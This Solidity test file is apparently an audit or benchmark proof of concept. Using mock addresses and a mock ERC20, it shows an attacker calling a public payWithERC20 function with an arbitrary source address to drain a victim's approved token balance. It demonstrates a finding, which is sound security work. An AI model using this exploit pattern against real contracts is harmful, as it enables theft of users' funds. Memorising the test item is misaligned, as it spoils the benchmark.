// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves blueprint (normal setup for agent creation)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates an agent normally, paying 100e18 fee
        vm.prank(victim);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)), "base64Proposal", address(0), "serverURL", address(mockToken)
        );

        uint256 victimBefore = mockToken.balanceOf(victim);
        assertGt(victimBefore, 0, "victim should have remaining balance");

        // Attacker abuses public payWithERC20 arbitrary fromAddress to drain victim
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), victimBefore, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 0, "victim should be drained");
        assertEq(mockToken.balanceOf(attacker), victimBefore, "attacker should gain victim funds");
    }
}
